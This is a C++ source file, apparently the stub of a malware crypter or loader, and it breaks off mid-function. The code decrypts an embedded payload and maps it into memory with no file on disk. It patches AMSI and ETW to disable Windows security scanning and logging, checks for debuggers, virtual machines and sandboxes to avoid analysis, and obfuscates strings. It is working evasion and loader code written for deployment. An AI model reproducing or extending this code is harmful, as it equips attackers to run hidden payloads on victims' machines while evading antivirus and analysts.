// Loader. MinGW-w64, no console, no dropped file on the happy path.
//
// The builder rewrites: the key define, the embedded array comment, every
// "ENCRYPTED_x" literal, and the toggle comments inside the toggle block.
//
// The payload is mapped into this process: no child, no temp file, no RWX.

#define _WIN32_WINNT 0x0601
#define WINVER 0x0601

#define _WIN32_WINNT 0x0601
#define WINVER 0x0601

#include <windows.h>
#include <tlhelp32.h>
#include <ctype.h>
#include <string.h>
#include <cstdint>
#include <string>
#include <vector>

#if defined(_MSC_VER)
#include <intrin.h>
#endif

#define DECRYPTION_KEY "DECRYPTION_KEY_PLACEHOLDER"

//#define _DEBUG

// the payload is a /FIXED image: its absolute addresses are baked to
// 0x140000000, the base a mingw or msvc exe defaults to. if this loader owns
// that base the payload can never be mapped in-process, so give the loader
// ASLR and let it sit anywhere but there.
#if defined(_MSC_VER)
#pragma comment(linker, "/DYNAMICBASE")
#elif defined(__GNUC__)
__asm__(".section .drectve\n"
        ".ascii \" -dynamicbase\"\n"
        ".text\n");
#endif


// EMBEDDED_EXE_DATA_PLACEHOLDER

// PROTECTION_TOGGLES_START
// ANTI_DEBUG_TOGGLE
// ANTI_VM_TOGGLE
// ANTI_SANDBOX_TOGGLE
// BYPASS_AMSI_TOGGLE
// PATCH_ETW_TOGGLE
// PROTECTION_TOGGLES_END

// the payload is a /FIXED image: its absolute addresses are baked to
// 0x140000000, the base a mingw or msvc exe defaults to. if this loader owns
// that base the payload has nowhere to go, so the loader itself gets ASLR.
#if defined(_MSC_VER)
#pragma comment(linker, "/DYNAMICBASE")
#elif defined(__GNUC__)
__asm__(
    ".section .drectve\n"
    ".ascii \" -dynamicbase\"\n"
    ".text\n");
#endif

// ---------------------------------------------------------------------------
// string decode
//
// The php encoder stores (plain ^ key) + 1. The +1 keeps 0x00 out of the
// literal so a NUL never truncates it. Nothing here parses "\x" text: the
// compiler already turned those escapes into raw bytes.
// ---------------------------------------------------------------------------
static unsigned char HexVal(char c) {
    if (c >= '0' && c <= '9') return (unsigned char)(c - '0');
    if (c >= 'a' && c <= 'f') return (unsigned char)(c - 'a' + 10);
    if (c >= 'A' && c <= 'F') return (unsigned char)(c - 'A' + 10);
    return 0;
}

// the builder can hand a literal over in two shapes:
//   raw bytes    - the compiler already turned \xNN into bytes       (byte path)
//   text escapes - "\\xNN" survives the compile as five characters  (text path)
// pick by the shape of the input, so encoder and loader never have to
// move in lockstep again.
static bool LooksLikeTextEscapes(const std::string& s) {
    if (s.size() < 8) return false;

    size_t escapes = 0;
    for (size_t i = 0; i + 3 < s.size(); ) {
        if (s[i] == '\\' && s[i + 1] == 'x') { escapes++; i += 4; }
        else i++;
    }
    return escapes > 0 && (escapes * 4) >= (s.size() / 2);
}

std::string DecryptString(const std::string& encrypted) {
    std::string key = DECRYPTION_KEY;
    const size_t keyLen = key.size();
    if (!keyLen || encrypted.empty()) return std::string();

    std::string out;

    if (LooksLikeTextEscapes(encrypted)) {
        out.reserve(encrypted.size() / 4);
        for (size_t i = 0; i + 3 < encrypted.size(); ) {
            if (encrypted[i] == '\\' && encrypted[i + 1] == 'x') {
                unsigned char byte = (unsigned char)((HexVal(encrypted[i + 2]) << 4) | HexVal(encrypted[i + 3]));
                out += (char)((unsigned char)((byte - 1) & 0xFF) ^ (unsigned char)key[out.size() % keyLen]);
                i += 4;
            }
            else {
                i++;
            }
        }
    }
    else {
        out.resize(encrypted.size(), '\0');
        for (size_t i = 0; i < encrypted.size(); i++) {
            unsigned char c = (unsigned char)encrypted[i];
            out[i] = (char)((unsigned char)((c - 1) & 0xFF) ^ (unsigned char)key[i % keyLen]);
        }
    }

    // strip anything the encoder padded, and drop a trailing NUL if present
    while (!out.empty() && out.back() == '\0') out.pop_back();
    return out;
}

// Encrypted strings (encrypted at build time by stub-builder.php)
namespace EncryptedStrings {
    const std::string REGISTRY_KEY_PATH = "ENCRYPTED_REGISTRY_KEY_PATH";
    const std::string REGISTRY_VALUE_AUTHENTICATION = "ENCRYPTED_REGISTRY_VALUE_AUTHENTICATION";
    const std::string REGISTRY_VALUE_BUILD_ID = "ENCRYPTED_REGISTRY_VALUE_BUILD_ID";

    const std::string NTDLL_DLL = "ENCRYPTED_NTDLL_DLL";
    const std::string AMSI_DLL = "ENCRYPTED_AMSI_DLL";
    const std::string ETW_EVENT_WRITE = "ENCRYPTED_ETW_EVENT_WRITE";
    const std::string AMSI_SCAN_BUFFER = "ENCRYPTED_AMSI_SCAN_BUFFER";

    const std::string AUTHENTICATION = "ENCRYPTED_AUTHENTICATION";
    const std::string BUILD_ID = "ENCRYPTED_BUILD_ID";
}

// ---------------------------------------------------------------------------
// small utilities
// ---------------------------------------------------------------------------
static DWORD WINAPI TrimThread(LPVOID);

static uint32_t g_rng = 1;

static void SeedRng() {
    LARGE_INTEGER pc;
    QueryPerformanceCounter(&pc);
    g_rng = (uint32_t)(pc.QuadPart ^ GetTickCount() ^ GetCurrentProcessId());
    if (!g_rng) g_rng = 0x9E3779B9;
}

static uint32_t Rand() {
    g_rng ^= g_rng << 13;
    g_rng ^= g_rng >> 17;
    g_rng ^= g_rng << 5;
    return g_rng;
}

static void PatchMem(void* address, const std::vector<uint8_t>& bytes) {
    if (!address || bytes.empty()) return;
    DWORD oldProtect = 0;
    if (VirtualProtect(address, bytes.size(), PAGE_EXECUTE_READWRITE, &oldProtect)) {
        memcpy(address, bytes.data(), bytes.size());
        VirtualProtect(address, bytes.size(), oldProtect, &oldProtect);
    }
}

void PatchETW() {
    if (!enable_patch_etw) return;

    std::string sNtdll = DecryptString(EncryptedStrings::NTDLL_DLL);
    if (sNtdll.empty()) return;

    HMODULE hNtdll = GetModuleHandleA(sNtdll.c_str());
    if (!hNtdll) return;

    std::string sFunc = DecryptString(EncryptedStrings::ETW_EVENT_WRITE);
    void* pEtwEventWrite = (void*)GetProcAddress(hNtdll, sFunc.c_str());
    if (pEtwEventWrite) {
        // xor eax, eax ; ret
        PatchMem(pEtwEventWrite, { 0x33, 0xC0, 0xC3 });
    }
}

void BypassAMSI() {
    if (!enable_bypass_amsi) return;

    std::string sAmsi = DecryptString(EncryptedStrings::AMSI_DLL);
    if (sAmsi.empty()) return;

    HMODULE hAmsi = GetModuleHandleA(sAmsi.c_str());
    if (!hAmsi) hAmsi = LoadLibraryA(sAmsi.c_str());
    if (!hAmsi) return;

    std::string sFunc = DecryptString(EncryptedStrings::AMSI_SCAN_BUFFER);
    void* pAmsiScanBuffer = (void*)GetProcAddress(hAmsi, sFunc.c_str());
    if (pAmsiScanBuffer) {
        // mov eax, E_INVALIDARG ; ret
        PatchMem(pAmsiScanBuffer, { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 });
    }
}

// ---------------------------------------------------------------------------
// environment gates
// ---------------------------------------------------------------------------
struct PebPrefix {
    unsigned char  InheritedAddressSpace;
    unsigned char  ReadImageFileExecOptions;
    unsigned char  BeingDebugged;
    unsigned char  pad;
    void*          Mutant;
    void*          ImageBaseAddress;
    void*          Ldr;
    void*          ProcessParameters;
    void*          SubSystemData;
    void*          ProcessHeap;
};

static PebPrefix* PebAddress() {
#if defined(_MSC_VER)
  #if defined(_WIN64)
    return (PebPrefix*)__readgsqword(0x60);
  #else
    return (PebPrefix*)__readfsdword(0x30);
  #endif
#elif defined(__x86_64__)
    void* peb = 0;
    __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(peb));
    return (PebPrefix*)peb;
#else
    void* peb = 0;
    __asm__ __volatile__("movl %%fs:0x30, %0" : "=r"(peb));
    return (PebPrefix*)peb;
#endif
}

// ---------------------------------------------------------------------------
// guarded read: a bad offset returns false instead of faulting
// ---------------------------------------------------------------------------
static bool SafeRead(const void* addr, void* out, size_t n) {
    if (!addr || !out || !n) return false;

    MEMORY_BASIC_INFORMATION mbi{};
    if (!VirtualQuery(addr, &mbi, sizeof(mbi))) return false;
    if (mbi.State != MEM_COMMIT) return false;
    if (mbi.Protect & PAGE_NOACCESS) return false;
    if (mbi.Protect & PAGE_GUARD) return false;

    const unsigned char* start = (const unsigned char*)addr;
    const unsigned char* regionEnd = (const unsigned char*)mbi.BaseAddress + mbi.RegionSize;
    if (start + n > regionEnd) return false;

    memcpy(out, addr, n);
    return true;
}

static bool DebuggerAttached() {
    if (IsDebuggerPresent()) return true;

    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    if (remote) return true;

    unsigned char* peb = (unsigned char*)PebAddress();
    if (!peb) return false;

    // every read goes through SafeRead: a wrong offset or a hooked page returns
    // "clean" instead of taking the loader down before the registry write
    unsigned char beingDebugged = 0;
    if (SafeRead(peb + 0x02, &beingDebugged, sizeof(beingDebugged)) && beingDebugged) return true;

    // NtGlobalFlag sits right after the 12 pointers in the 64-bit PEB
    unsigned long globalFlag = 0;
    if (SafeRead(peb + 0xBC, &globalFlag, sizeof(globalFlag)) && (globalFlag & 0x70)) return true;

    // a debugger widens the process heap header flags. HEAP_GROWABLE (0x2) is
    // set on every normal heap, so it must stay out of the mask - only the
    // three FLG_HEAP_* bits say a debugger touched the heap.
    void* processHeap = NULL;
    if (SafeRead(peb + 0x30, &processHeap, sizeof(processHeap)) && processHeap) {
        unsigned long heapFlags = 0;
        if (SafeRead((unsigned char*)processHeap + 0x70, &heapFlags, sizeof(heapFlags))
            && (heapFlags & 0x70)) return true;
    }

    return false;
}

// uptime in ms. GetTickCount (Win2000) instead of GetTickCount64 (Vista):
// the old mingw headers on the builder do not declare the 64-bit one, and the
// wrap at 49.7 days is harmless for a two minute gate.
static unsigned long long UptimeMs() {
    return (unsigned long long)GetTickCount();
}

static bool TimingAnomaly() {
    LARGE_INTEGER freq, a, b;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&a);

    volatile uint64_t spin = 0;
    for (int i = 0; i < 150000; i++) spin += (uint64_t)i;

    QueryPerformanceCounter(&b);
    double ms = (double)(b.QuadPart - a.QuadPart) * 1000.0 / (double)freq.QuadPart;
    return ms > 200.0;
}

static bool VirtualMachine() {
    // the cpuid hypervisor bit is NOT a VM tell on its own: Windows 11 with
    // VBS / Core Isolation / Hyper-V runs bare metal with that bit set. only
    // a BIOS string is strong enough to fail the loader over.
    bool hypervisorBit = false;

#if defined(_MSC_VER)
    int regs[4] = { 0, 0, 0, 0 };
    __cpuid(regs, 1);
    hypervisorBit = ((unsigned)regs[2] & (1u << 31)) != 0;
#elif defined(__x86_64__) || defined(__i386__)
    unsigned int eax = 0, ebx = 0, ecx = 0, edx = 0;
    __asm__ __volatile__("cpuid" : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx) : "a"(1), "c"(0));
    hypervisorBit = (ecx & (1u << 31)) != 0;
#endif

    (void)hypervisorBit;

    HKEY hKey = 0;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "HARDWARE\\DESCRIPTION\\System\\BIOS", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        static const char* marks[] = { "vmware", "virtualbox", "vbox", "qemu", "kvm", "xen", "hyper-v", "bochs", "parallels" };
        static const char* values[] = { "SystemManufacturer", "SystemProductName", "BIOSVendor", "BaseBoardManufacturer" };

        char buf[256];
        bool hit = false;
        for (size_t v = 0; v < sizeof(values) / sizeof(values[0]) && !hit; v++) {
            DWORD size = sizeof(buf), type = 0;
            if (RegQueryValueExA(hKey, values[v], 0, &type, (BYTE*)buf, &size) != ERROR_SUCCESS) continue;

            for (char* c = buf; *c; c++) *c = (char)tolower((unsigned char)*c);
            for (size_t m = 0; m < sizeof(marks) / sizeof(marks[0]); m++) {
                if (strstr(buf, marks[m])) { hit = true; break; }
            }
        }
        RegCloseKey(hKey);
        if (hit) return true;
    }
    return false;
}

static int ProcessCount() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    int n = 0;
    if (Process32FirstW(snap, &pe)) {
        do { n++; } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return n;
}

// true = looks like real hardware with a person on it
bool is_safe_environment() {
    if (enable_anti_vm) {
        SYSTEM_INFO si{};
        GetSystemInfo(&si);
        if (si.dwNumberOfProcessors < 2) return false;

        MEMORYSTATUSEX ms{};
        ms.dwLength = sizeof(ms);
        if (GlobalMemoryStatusEx(&ms) && ms.ullTotalPhys < (4ULL * 1024 * 1024 * 1024)) return false;

        ULARGE_INTEGER freeBytes{}, totalBytes{};
        if (GetDiskFreeSpaceExA("C:\\", &freeBytes, &totalBytes, NULL)) {
            // total, not free: a full machine is still a real machine
            if (totalBytes.QuadPart < (60ULL * 1024 * 1024 * 1024)) return false;
        }
        if (VirtualMachine()) return false;
    }

    if (enable_anti_sandbox) {
        if (GetSystemMetrics(SM_CXSCREEN) < 1024 || GetSystemMetrics(SM_CYSCREEN) < 768) return false;
        // 10 minutes of uptime used to be required; a two minute boot is not a
        // sandbox, it is someone double-clicking the moment they log in.
        if (UptimeMs() < 2ULL * 60ULL * 1000ULL) return false;
        if (ProcessCount() < 15) return false;

        POINT p{};
        if (GetCursorPos(&p) && p.x == 0 && p.y == 0) return false;       // dead centre of nowhere
    }

    return true;
}

bool IsDebuggerPresentCheck() {
    if (!enable_anti_debug) return false;
    return DebuggerAttached() || TimingAnomaly();
}

bool IsParentProcessExplorer() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;

    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);

    DWORD parentPid = 0;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (pe.th32ProcessID == GetCurrentProcessId()) {
                parentPid = pe.th32ParentProcessID;
                break;
            }
        } while (Process32NextW(snap, &pe));
    }

    bool isExplorer = false;
    if (parentPid) {
        if (Process32FirstW(snap, &pe)) {
            do {
                if (pe.th32ProcessID == parentPid) {
                    isExplorer = (_wcsicmp(pe.szExeFile, L"explorer.exe") == 0);
                    break;
                }
            } while (Process32NextW(snap, &pe));
        }
    }
    CloseHandle(snap);
    return isExplorer;
}

void SleepObfuscated(DWORD milliseconds) {
    const DWORD chunk = 137;
    while (milliseconds > 0) {
        DWORD slice = milliseconds > chunk ? chunk : milliseconds;
        Sleep(slice);
        milliseconds -= slice;

        volatile int dummy = 0;
        for (int j = 0; j < 64; j++) dummy += j;
    }
}

// ---------------------------------------------------------------------------
// registry: the stub reads ownerid + build id from here
// ---------------------------------------------------------------------------
static std::wstring Widen(const std::string& s) {
    if (s.empty()) return std::wstring();
    int needed = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), NULL, 0);
    std::wstring out((size_t)needed, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), &out[0], needed);
    return out;
}

static bool WriteRegString(HKEY root, const std::wstring& sub, const std::wstring& name, const std::wstring& value) {
    HKEY hKey = 0;
    if (RegCreateKeyExW(root, sub.c_str(), 0, NULL, REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL) != ERROR_SUCCESS)
        return false;

    LONG rc = RegSetValueExW(hKey, name.c_str(), 0, REG_SZ, (const BYTE*)value.c_str(),
        (DWORD)((value.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(hKey);
    return rc == ERROR_SUCCESS;
}

bool WriteAuthToRegistry(const std::string& auth) {
    std::wstring keyPath = Widen(DecryptString(EncryptedStrings::REGISTRY_KEY_PATH));
    std::wstring valueName = Widen(DecryptString(EncryptedStrings::REGISTRY_VALUE_AUTHENTICATION));
    if (keyPath.empty() || valueName.empty()) return false;
    return WriteRegString(HKEY_CURRENT_USER, keyPath, valueName, Widen(auth));
}

bool WriteBuildIDToRegistry(const std::string& buildId) {
    std::wstring keyPath = Widen(DecryptString(EncryptedStrings::REGISTRY_KEY_PATH));
    std::wstring valueName = Widen(DecryptString(EncryptedStrings::REGISTRY_VALUE_BUILD_ID));
    if (keyPath.empty() || valueName.empty()) return false;
    return WriteRegString(HKEY_CURRENT_USER, keyPath, valueName, Widen(buildId));
}

// ---------------------------------------------------------------------------
// payload mapping
// ---------------------------------------------------------------------------
typedef struct _LOADER_DELAY_DESC {
    DWORD Attributes;
    DWORD Name;
    DWORD ModuleHandle;
    DWORD ImportAddressTable;
    DWORD ImportNameTable;
    DWORD BoundImportAddressTable;
    DWORD UnloadInformationTable;
    DWORD TimeDateStamp;
} LOADER_DELAY_DESC;

static void* ResolveModule(const char* name) {
    HMODULE h = GetModuleHandleA(name);
    if (h) return (void*)h;
    return (void*)LoadLibraryA(name);
}

static bool FixImports(unsigned char* base) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);

    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (dir->Size) {
        IMAGE_IMPORT_DESCRIPTOR* desc = (IMAGE_IMPORT_DESCRIPTOR*)(base + dir->VirtualAddress);
        for (; desc->Name; desc++) {
            void* mod = ResolveModule((const char*)(base + desc->Name));
            if (!mod) return false;

            IMAGE_THUNK_DATA* names = (IMAGE_THUNK_DATA*)(base + (desc->OriginalFirstThunk ? desc->OriginalFirstThunk : desc->FirstThunk));
            IMAGE_THUNK_DATA* iat = (IMAGE_THUNK_DATA*)(base + desc->FirstThunk);

            for (; names->u1.AddressOfData; names++, iat++) {
                void* fn = 0;
                if (names->u1.Ordinal & IMAGE_ORDINAL_FLAG) {
                    fn = (void*)GetProcAddress((HMODULE)mod, (LPCSTR)(ULONG_PTR)(names->u1.Ordinal & 0xFFFF));
                } else {
                    IMAGE_IMPORT_BY_NAME* ibn = (IMAGE_IMPORT_BY_NAME*)(base + names->u1.AddressOfData);
                    fn = (void*)GetProcAddress((HMODULE)mod, (LPCSTR)ibn->Name);
                }
                if (!fn) return false;
                iat->u1.Function = (ULONGLONG)fn;
            }
        }
    }

    dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT];
    if (dir->Size) {
        LOADER_DELAY_DESC* desc = (LOADER_DELAY_DESC*)(base + dir->VirtualAddress);
        for (; desc->Name; desc++) {
            void* mod = ResolveModule((const char*)(base + desc->Name));
            if (!mod) return false;

            IMAGE_THUNK_DATA* names = (IMAGE_THUNK_DATA*)(base + desc->ImportNameTable);
            IMAGE_THUNK_DATA* iat = (IMAGE_THUNK_DATA*)(base + desc->ImportAddressTable);

            for (; names->u1.AddressOfData; names++, iat++) {
                void* fn = 0;
                if (names->u1.Ordinal & IMAGE_ORDINAL_FLAG) {
                    fn = (void*)GetProcAddress((HMODULE)mod, (LPCSTR)(ULONG_PTR)(names->u1.Ordinal & 0xFFFF));
                } else {
                    IMAGE_IMPORT_BY_NAME* ibn = (IMAGE_IMPORT_BY_NAME*)(base + names->u1.AddressOfData);
                    fn = (void*)GetProcAddress((HMODULE)mod, (LPCSTR)ibn->Name);
                }
                if (!fn) return false;
                iat->u1.Function = (ULONGLONG)fn;
            }
            desc->ModuleHandle = (DWORD)(ULONG_PTR)mod;
        }
    }
    return true;
}

static void ApplyRelocations(unsigned char* base, ULONGLONG delta) {
    if (!delta) return;

    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!dir->Size) return;

    IMAGE_BASE_RELOCATION* block = (IMAGE_BASE_RELOCATION*)(base + dir->VirtualAddress);
    unsigned char* end = (unsigned char*)block + dir->Size;

    while ((unsigned char*)block < end && block->SizeOfBlock) {
        unsigned count = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        WORD* entry = (WORD*)((unsigned char*)block + sizeof(IMAGE_BASE_RELOCATION));

        for (unsigned i = 0; i < count; i++) {
            unsigned type = entry[i] >> 12;
            unsigned offset = entry[i] & 0x0FFF;
            unsigned char* target = base + block->VirtualAddress + offset;

            if (type == IMAGE_REL_BASED_DIR64) *(ULONGLONG*)target += delta;
            else if (type == IMAGE_REL_BASED_HIGHLOW) *(DWORD*)target += (DWORD)delta;
        }
        block = (IMAGE_BASE_RELOCATION*)((unsigned char*)block + block->SizeOfBlock);
    }
}

static void RunTlsCallbacks(unsigned char* base) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (!dir->Size) return;

    IMAGE_TLS_DIRECTORY* tls = (IMAGE_TLS_DIRECTORY*)(base + dir->VirtualAddress);
    if (!tls->AddressOfCallBacks) return;

    typedef void(__stdcall * TlsCallback)(void*, DWORD, void*);
    TlsCallback* cb = (TlsCallback*)tls->AddressOfCallBacks;
    for (; *cb; cb++) (*cb)((void*)base, DLL_PROCESS_ATTACH, 0);
}

// protections per section: nothing stays RWX, which is what most scanners
// flag first
static void SetSectionProtections(unsigned char* base) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);

    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        DWORD ch = sec->Characteristics;
        DWORD protect = PAGE_READONLY;

        if (ch & IMAGE_SCN_MEM_EXECUTE)        protect = (ch & IMAGE_SCN_MEM_WRITE) ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
        else if (ch & IMAGE_SCN_MEM_WRITE)    protect = PAGE_READWRITE;
        else if (!(ch & IMAGE_SCN_MEM_READ))  protect = PAGE_NOACCESS;

        DWORD old = 0;
        VirtualProtect(base + sec->VirtualAddress, sec->Misc.VirtualSize, protect, &old);
    }
}

// the mapped image is not in the loader's module list, so its TLS slot and
// its unwind table have to be registered by hand - without both, thread_local
// storage reads garbage and any C++ try/catch unwinds into nothing
static void SetupTls(unsigned char* base, IMAGE_NT_HEADERS* nt) {
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (!dir->Size) return;

    IMAGE_TLS_DIRECTORY* tls = (IMAGE_TLS_DIRECTORY*)(base + dir->VirtualAddress);
    if (!tls->AddressOfIndex) return;

    DWORD index = TlsAlloc();
    if (index == TLS_OUT_OF_INDEXES) return;
    *(DWORD*)(ULONG_PTR)tls->AddressOfIndex = index;

    if (!tls->StartAddressOfRawData || tls->EndAddressOfRawData <= tls->StartAddressOfRawData) {
        TlsSetValue(index, NULL);
        return;
    }

    SIZE_T size = (SIZE_T)(tls->EndAddressOfRawData - tls->StartAddressOfRawData) + tls->SizeOfZeroFill;
    size = (size + 15) & ~(SIZE_T)15;

    void* block = VirtualAlloc(NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!block) { TlsSetValue(index, NULL); return; }

    memcpy(block, (void*)(ULONG_PTR)tls->StartAddressOfRawData,
        (SIZE_T)(tls->EndAddressOfRawData - tls->StartAddressOfRawData));
    TlsSetValue(index, block);
}

// "RtlAddFunctionTable" never appears as text in the image - the string is
// one of the tells manual-map hunters look for
static void RevealApiName(char* out, const unsigned char* enc, size_t n) {
    for (size_t i = 0; i < n; i++) out[i] = (char)(enc[i] ^ (unsigned char)(0x5A + i * 7));
    out[n] = 0;
}

static void RegisterExceptionTable(unsigned char* base, IMAGE_NT_HEADERS* nt) {
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
    if (!dir->Size || !dir->VirtualAddress) return;

    std::string sNtdll = DecryptString(EncryptedStrings::NTDLL_DLL);
    if (sNtdll.empty()) return;

    HMODULE ntdll = GetModuleHandleA(sNtdll.c_str());
    if (!ntdll) return;

    static const unsigned char encName[] = {
        0x08, 0x15, 0x04, 0x2E, 0x12, 0x19, 0xC2, 0xFE, 0xFC, 0xFA, 0xD4, 0xCE,
        0xC1, 0xDB, 0xE8, 0xA2, 0xA8, 0xBD, 0xBD
    };
    char name[sizeof(encName) + 1];
    RevealApiName(name, encName, sizeof(encName));

    typedef BOOLEAN(__stdcall * AddFn)(PRUNTIME_FUNCTION, DWORD, DWORD64);
    AddFn add = (AddFn)GetProcAddress(ntdll, name);
    if (!add) return;

    add((PRUNTIME_FUNCTION)(base + dir->VirtualAddress),
        dir->Size / sizeof(RUNTIME_FUNCTION), (DWORD64)(ULONG_PTR)base);
}

// rva -> pointer into the file bytes, so the reloc walk happens before the
// image is mapped anywhere
static const unsigned char* RvaToFilePtr(const unsigned char* src, IMAGE_NT_HEADERS* nt, DWORD rva) {
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        DWORD va = sec->VirtualAddress;
        DWORD vsize = sec->Misc.VirtualSize ? sec->Misc.VirtualSize : sec->SizeOfRawData;
        if (rva >= va && rva < va + vsize)
            return src + sec->PointerToRawData + (rva - va);
    }
    return src + rva;                       // headers
}

// true when the reloc directory holds at least one real entry. a /FIXED image
// still carries the directory header, so Size alone proves nothing.
static bool HasUsableRelocs(const unsigned char* src, IMAGE_NT_HEADERS* nt) {
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!dir->VirtualAddress || dir->Size < sizeof(IMAGE_BASE_RELOCATION)) return false;

    const unsigned char* block = RvaToFilePtr(src, nt, dir->VirtualAddress);
    const unsigned char* end = block + dir->Size;

    long entries = 0;
    while (block + sizeof(IMAGE_BASE_RELOCATION) <= end) {
        const IMAGE_BASE_RELOCATION* br = (const IMAGE_BASE_RELOCATION*)block;
        if (!br->SizeOfBlock) break;

        const WORD* item = (const WORD*)((const unsigned char*)br + sizeof(IMAGE_BASE_RELOCATION));
        const long count = (long)((br->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD));
        for (long i = 0; i < count; i++) {
            if ((item[i] >> 12) != IMAGE_REL_BASED_ABSOLUTE) entries++;    // 0 is padding
        }
        block += br->SizeOfBlock;
    }
    return entries > 0;
}

static bool MapPayload(std::vector<uint8_t>& image) {
    if (image.size() < sizeof(IMAGE_DOS_HEADER)) return false;

    unsigned char* src = image.data();
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)src;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;

    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(src + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) return false;
    if (nt->OptionalHeader.SizeOfImage == 0 || nt->OptionalHeader.SizeOfImage > (256u << 20)) return false;

    const ULONGLONG preferred = nt->OptionalHeader.ImageBase;
    unsigned char* base = (unsigned char*)VirtualAlloc((void*)preferred, nt->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!base && preferred) {
        // a /FIXED image carries no usable relocations - mapping it somewhere
        // else leaves every absolute address pointing at the old base and the
        // first call inside the payload faults. if the base is taken and there
        // is nothing to relocate, take the disk path instead of dying.
        if (!HasUsableRelocs(src, nt)) return false;

        base = (unsigned char*)VirtualAlloc(NULL, nt->OptionalHeader.SizeOfImage,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    }
    if (!base) return false;

    if (nt->OptionalHeader.SizeOfHeaders > image.size()
        || nt->OptionalHeader.SizeOfHeaders > nt->OptionalHeader.SizeOfImage) {
        VirtualFree(base, 0, MEM_RELEASE);
        return false;
    }
    memcpy(base, src, nt->OptionalHeader.SizeOfHeaders);

    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (!sec->SizeOfRawData) continue;
        if ((size_t)sec->PointerToRawData + sec->SizeOfRawData > image.size()) {
            VirtualFree(base, 0, MEM_RELEASE);
            return false;
        }
        // the destination has to stay inside the allocation, or the copy eats
        // whatever VirtualAlloc put next to it
        if ((size_t)sec->VirtualAddress + sec->SizeOfRawData > nt->OptionalHeader.SizeOfImage) {
            VirtualFree(base, 0, MEM_RELEASE);
            return false;
        }
        memcpy(base + sec->VirtualAddress, src + sec->PointerToRawData, sec->SizeOfRawData);
    }

    ApplyRelocations(base, (ULONGLONG)((ULONG_PTR)base - preferred));

    if (!FixImports(base)) {
        VirtualFree(base, 0, MEM_RELEASE);
        return false;
    }

    SetupTls(base, nt);
    RegisterExceptionTable(base, nt);

    RunTlsCallbacks(base);
    SetSectionProtections(base);

    // the decrypted copy has done its job
    // cache the entry RVA before the decrypted copy is wiped. nt points into
    // that buffer, so a wiped header reads AddressOfEntryPoint as 0 and the
    // "entry" becomes the base - which is the MZ header, not code.
    const DWORD entryRva = nt->OptionalHeader.AddressOfEntryPoint;

    SecureZeroMemory(image.data(), image.size());

    // trims our own header a few seconds in, once the payload has settled
    CreateThread(NULL, 0, TrimThread, NULL, 0, NULL);

